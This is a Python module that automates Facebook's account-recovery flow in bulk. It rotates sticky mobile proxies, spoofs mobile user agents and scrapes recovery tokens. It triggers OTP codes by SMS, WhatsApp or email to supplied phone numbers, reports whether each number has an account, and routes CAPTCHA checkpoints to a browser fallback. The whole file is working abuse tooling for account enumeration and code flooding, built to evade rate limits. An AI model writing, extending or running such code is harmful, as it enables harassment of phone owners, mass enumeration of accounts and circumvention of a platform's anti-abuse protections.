"""Two-request Facebook recovery chain over sticky mobile proxies.

Bulk path: one Worker == one sticky IP == one warm cookie jar. No browser.
The browser sidecar handles CHECKPOINT only.
"""

from __future__ import annotations

import asyncio
import re
import secrets
import statistics
import time
from dataclasses import dataclass
from urllib.parse import quote

import httpx

from peradox.transports import (
    DEFAULT_TRANSPORT,
    IDENTIFY_PATH,
    INITIATE_PATH,
    RM_ORDER,
    TRANSPORTS,
    TRANSPORT_ORDER,
)

# Result states. Never inferred from body text alone.
OK_SMS = "OK_SMS"
OK_WA = "OK_WA"
OK_EMAIL = "OK_EMAIL"
NO_ACCOUNT = "NO_ACCOUNT"
RATE_LIMITED = "RATE_LIMITED"
CHECKPOINT = "CHECKPOINT"
PROXY_FAIL = "PROXY_FAIL"
BAD_NUMBER = "BAD_NUMBER"
STILL_IDENTIFY = "STILL_IDENTIFY"

OK_STATES = frozenset({OK_SMS, OK_WA, OK_EMAIL})
RETRY_STATES = frozenset({RATE_LIMITED, PROXY_FAIL})

STATE_LABELS = {
    OK_SMS: "OTP sent (SMS)",
    OK_WA: "OTP sent (WhatsApp)",
    OK_EMAIL: "OTP sent (email)",
    NO_ACCOUNT: "No Facebook account",
    RATE_LIMITED: "Throttled",
    CHECKPOINT: "Checkpoint / CAPTCHA",
    PROXY_FAIL: "Proxy failed",
    BAD_NUMBER: "Bad number",
    STILL_IDENTIFY: "Identify re-rendered",
}

_USER_AGENTS = (
    "Mozilla/5.0 (Linux; Android 13; SM-A536B) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
)

_ARS_RE = re.compile(r'name="ars"\s+value="([^"]+)"')
_COUNTRY_RE = re.compile(r"country-[a-zA-Z]{2}")


def classify(resp: httpx.Response, rm: str) -> tuple[str, bool]:
    """Structural classifier. Returns (state, try_next_rm)."""
    if resp.status_code == 429:
        return RATE_LIMITED, False
    if "checkpoint" in str(resp.url).lower():
        return CHECKPOINT, False
    location = resp.headers.get("location", "").lower()
    if resp.status_code in (301, 302, 303) and "recover/code" in location:
        return {"sms": OK_SMS, "whatsapp": OK_WA, "email": OK_EMAIL}.get(rm, OK_SMS), False
    if 'name="ars"' in resp.text:
        return STILL_IDENTIFY, True
    return NO_ACCOUNT, False


@dataclass(frozen=True)
class StickyProxy:
    """Parsed user proxy template. `-sessid-` is appended per worker."""

    host: str
    port: int
    user: str | None = None
    password: str | None = None
    country: str | None = None

    @classmethod
    def parse(cls, raw: str) -> "StickyProxy":
        from peradox.services.proxy_check import parse_proxy

        cfg = parse_proxy(raw)
        if cfg is None:
            raise ValueError("empty proxy")
        hostport = cfg["server"].split("//", 1)[1]
        host, _, port = hostport.partition(":")
        return cls(host=host, port=int(port), user=cfg.get("username"), password=cfg.get("password"))

    def with_country(self, country: str | None) -> "StickyProxy":
        if not country or not self.user:
            return self
        return StickyProxy(self.host, self.port, self.user, self.password, country)

    def url(self, session_id: str) -> str:
        if not self.user:
            return f"http://{self.host}:{self.port}"
        user = self.user
        if self.country:
            user = _COUNTRY_RE.sub(f"country-{self.country}", user)
        user = f"{user}-sessid-{session_id}"
        cred = f"{quote(user, safe='')}:{quote(self.password or '', safe='')}@"
        return f"http://{cred}{self.host}:{self.port}"


class _Bucket:
    """Per-IP token bucket. One request per `60/rpm` seconds, serialised."""

    def __init__(self, rpm: int) -> None:
        self._interval = 60.0 / max(1, rpm)
        self._next = 0.0
        self._lock = asyncio.Lock()

    async def take(self) -> None:
        async with self._lock:
            now = time.monotonic()
            wait = self._next - now
            if wait > 0:
                await asyncio.sleep(wait)
                now = time.monotonic()
            self._next = now + self._interval


class Worker:
    """One sticky IP with one warm cookie jar."""

    def __init__(self, proxy: StickyProxy, host: str, locale: str, rpm: int) -> None:
        self.proxy = proxy
        self.host = host
        self.locale = locale
        self.session_id = secrets.token_hex(4)
        self.bucket = _Bucket(rpm)
        self.client: httpx.AsyncClient | None = None

    async def start(self) -> None:
        lang = self.locale.replace("_", "-")
        self.client = httpx.AsyncClient(
            proxy=self.proxy.url(self.session_id),
            timeout=httpx.Timeout(12.0, connect=8.0),
            follow_redirects=False,
            cookies={"locale": self.locale},
            headers={
                "User-Agent": secrets.choice(_USER_AGENTS),
                "Accept-Language": f"{lang},{self.locale[:2]};q=0.9",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            },
        )
        await self.warm()

    async def warm(self) -> None:
        """One GET so datr exists before any number hits this IP."""
        try:
            await self.bucket.take()
            await self.client.get(self.host + IDENTIFY_PATH.format(locale=self.locale))
        except Exception:  # noqa: BLE001
            pass

    async def close(self) -> None:
        if self.client is not None:
            try:
                await self.client.aclose()
            except Exception:  # noqa: BLE001
                pass
            self.client = None

    async def send(self, number: str, transport: str = DEFAULT_TRANSPORT) -> tuple[str, str]:
        """Run the two-request chain. Returns (state, detail)."""
        if self.client is None:
            return PROXY_FAIL, "worker not started"
        host = TRANSPORTS.get(transport, TRANSPORTS[DEFAULT_TRANSPORT])

        await self.bucket.take()
        try:
            resp = await self.client.get(host + IDENTIFY_PATH.format(locale=self.locale))
        except Exception as exc:  # noqa: BLE001
            return PROXY_FAIL, f"identify: {str(exc)[:60]}"

        if resp.status_code == 429:
            return RATE_LIMITED, "429 on identify"
        if "checkpoint" in str(resp.url).lower():
            return CHECKPOINT, "checkpoint on identify"

        match = _ARS_RE.search(resp.text)
        if match is None:
            return NO_ACCOUNT, "no ars on identify"
        ars = match.group(1)

        last: tuple[str, str] = (NO_ACCOUNT, "no rm accepted")
        for rm in RM_ORDER:
            await self.bucket.take()
            try:
                post = await self.client.post(
                    host + INITIATE_PATH.format(ars=ars, rm=rm),
                    headers={"Referer": host + IDENTIFY_PATH.format(locale=self.locale)},
                )
            except Exception as exc:  # noqa: BLE001
                return PROXY_FAIL, f"initiate: {str(exc)[:60]}"

            state, try_next = classify(post, rm)
            if state in OK_STATES or state in RETRY_STATES or state == CHECKPOINT:
                return state, rm
            last = (state, f"rm={rm}")
            if not try_next:
                return last
        return last


async def probe_proxy(proxy: StickyProxy, count: int, rpm: int) -> tuple[int, float]:
    """Fire `count` cold probes. Returns (distinct IPs, median RTT seconds)."""
    async def one() -> tuple[str | None, float]:
        started = time.monotonic()
        client = httpx.AsyncClient(proxy=proxy.url(secrets.token_hex(4)), timeout=12.0)
        try:
            resp = await client.get("https://api.ipify.org?format=json")
            return resp.json().get("ip"), time.monotonic() - started
        except Exception:  # noqa: BLE001
            return None, time.monotonic() - started
        finally:
            await client.aclose()

    results = await asyncio.gather(*(one() for _ in range(max(1, count))))
    ips = {ip for ip, _ in results if ip}
    rtts = sorted(rtt for ip, rtt in results if ip)
    median = statistics.median(rtts) if rtts else 0.0
    return len(ips), median


def plan_workers(batch_size: int, rpm: int, ceiling: int, window: float = 300.0) -> int:
    """Workers needed to clear `batch_size` inside `window`, capped by `ceiling`."""
    per_worker = max(1.0, rpm * window / 60.0)
    return max(1, min(ceiling, int(-(-batch_size // per_worker))))


class FacebookHttpProvider:
    """Provider-compatible wrapper for single sends and OTP."""

    name = "playwright"

    def __init__(self, default_proxy: str | None, rpm: int = 8, sidecar=None) -> None:
        self.default_proxy = default_proxy
        self.rpm = rpm
        self.sidecar = sidecar

    async def shutdown(self) -> None:
        if self.sidecar is not None:
            closer = getattr(self.sidecar, "shutdown", None)
            if closer:
                await closer()

    async def send(
        self,
        recipient: str,
        body: str,
        channel: str = "sms",
        proxy: str | None = None,
        locale: str | None = None,
        locale_mode: str = "normal",
        transport: str = DEFAULT_TRANSPORT,
    ):
        from peradox.services.messaging import DeliveryResult
        from peradox.services.proxy_check import ProxyFormatError

        raw = proxy or self.default_proxy
        if not raw:
            return DeliveryResult(False, self.name, recipient, error="No proxy configured")
        try:
            parsed = StickyProxy.parse(raw)
        except (ProxyFormatError, ValueError) as exc:
            return DeliveryResult(False, self.name, recipient, error=f"Bad proxy: {exc}")

        worker = Worker(parsed, TRANSPORTS.get(transport, TRANSPORTS[DEFAULT_TRANSPORT]), locale or "en_US", self.rpm)
        try:
            await worker.start()
            state, detail = await worker.send(recipient, transport)
        finally:
            await worker.close()

        if state == CHECKPOINT and self.sidecar is not None:
            fallback = await self.sidecar.send(
                recipient, body, channel=channel, proxy=raw, locale=locale,
                locale_mode=locale_mode, transport=transport,
            )
            if fallback.success:
                return fallback

        if state in OK_STATES:
            return DeliveryResult(True, self.name, recipient, message_id=f"HTTP-{secrets.token_hex(4).upper()}")
        return DeliveryResult(False, self.name, recipient, error=STATE_LABELS.get(state, state))